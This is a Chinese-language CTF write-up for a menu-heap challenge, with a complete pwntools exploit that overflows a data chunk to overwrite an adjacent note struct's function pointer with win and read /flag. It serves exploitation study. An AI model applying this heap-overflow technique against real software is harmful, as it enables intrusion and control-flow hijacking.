# 06-heap-win（菜单堆）— 思路

- 来源：wp.doc（heap 部分）；题目文件 `题目/chall`
- exp：`exp.py`

## 结构
- 菜单：add / delete / show / edit，全局 `notes[8]`
- 每个 note = 0x18 结构体：`[0]` 数据指针、`[8]` 显示函数指针、`[0x10]` 序号
- add：`calloc(1,0x18)` 结构体（chunk 0x20）→ `calloc(1,0x40)` 数据块（chunk 0x50）

## 漏洞
`edit` 长度上限 0x90，但数据块只有 0x40 → 可越界写最多 0x50 字节。

## 布局与偏移（全从 top 顺序分配）
```
结构体0 (0x20) → 数据0 (0x50) → 结构体1 (0x20) → 数据1 (0x50)
数据0 用户区往后 0x40 = 结构体1 的 chunk 头；再 +0x10 = 结构体1 用户区
所以从数据0 写 0x58 字节 = 结构体1 的 [8]（函数指针）
```
`show` 是 `call [结构体+8]`，参数 `[结构体+0]` → 函数指针改成 `win`，`show(1)` 就跳进 `win` 读 /flag。

## 关键参数
| 项 | 值 |
|---|---|
| 越界写长度 | `0x60`（payload 0x58 + 8 字节 win） |
| 覆盖目标 | 结构体1 的 [8] 函数指针 |
| 状态 | ✅ 已拿 flag（无需泄露 libc） |
| 远程 | `HOST:PORT`（与 SROP 同端口，疑 wp 笔误，以题目为准） |

## 完整 exp

```python
﻿#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
06-heap-win（amd64 菜单堆）—— 题目：题目/chall
来源：wp.doc 里的完整 exp

思路：
 1. 菜单 add / delete / show / edit，全局 notes[8] 存指针；每个 note 是 0x18 结构体：
    [0] 数据指针、[8] 显示函数指针、[0x10] 序号
 2. add：先 calloc(1, 0x18) 出结构体（chunk 0x20），再 calloc(1, 0x40) 出数据块（chunk 0x50）
 3. 漏洞在 edit：长度检查允许到 0x90，但数据块只有 0x40 → 最多越界写 0x50 字节
 4. 堆布局：结构体0(0x20) → 数据0(0x50) → 结构体1(0x20) → 数据1(0x50)，全从 top 顺序分配
    数据0 往后 0x40 是结构体1 的 chunk 头，再过 0x10 才是结构体1 的用户区
    → 从数据0 写 0x58 字节正好落在结构体1 的 [8]（函数指针），总长 0x60 未超 0x90 限制
 5. show 的实现是 call [结构体+8]、参数 [结构体+0]
    → 把函数指针改成 win，show(1) 直接跳进 win → print_flag 读 /flag

要点：不需要泄露 libc、不需要 tcache 污染，就是"结构体存函数指针 + 相邻 chunk 可越界写"。
      被写坏的结构体1 chunk 头不用管，后面不再 free/alloc。
      本地没有 /flag 会打印 flag unavailable，可 `sudo sh -c 'echo flag > /flag'` 造一个。
"""
from pwn import *
context(arch='amd64', os='linux', log_level='debug')
elf = ELF('./chall')
win = elf.sym['win']

def add(idx):
    io.sendlineafter(b'choice> ', b'1')
    io.sendlineafter(b'index> ', str(idx).encode())

def edit(idx, length, data):
    io.sendlineafter(b'choice> ', b'4')
    io.sendlineafter(b'index> ', str(idx).encode())
    io.sendlineafter(b'length> ', str(length).encode())
    io.send(data)

io = remote('HOST:PORT', 32792)   # 注意：wp 里这个端口和 SROP 一样，可能是笔误，比赛时以题目为准
add(0)
add(1)
payload  = b'A' * 0x58                 # 覆盖到结构体1 的 [8]
payload += p64(win)                    # 函数指针 → win
edit(0, 0x60, payload)                 # 越界写
io.sendlineafter(b'choice> ', b'3')    # show(1) → call win
io.sendlineafter(b'index> ', b'1')
print(io.recvall(timeout=2).decode(errors='ignore'))

# ── 小抄：中文提示必须 .encode() ──────────────────────────────
# b'请选择操作：'         ❌ SyntaxError：bytes 字面量只允许 ASCII
# '请选择操作：'.encode()  ✅ 先 str 再编码成 bytes（默认 utf-8）
```
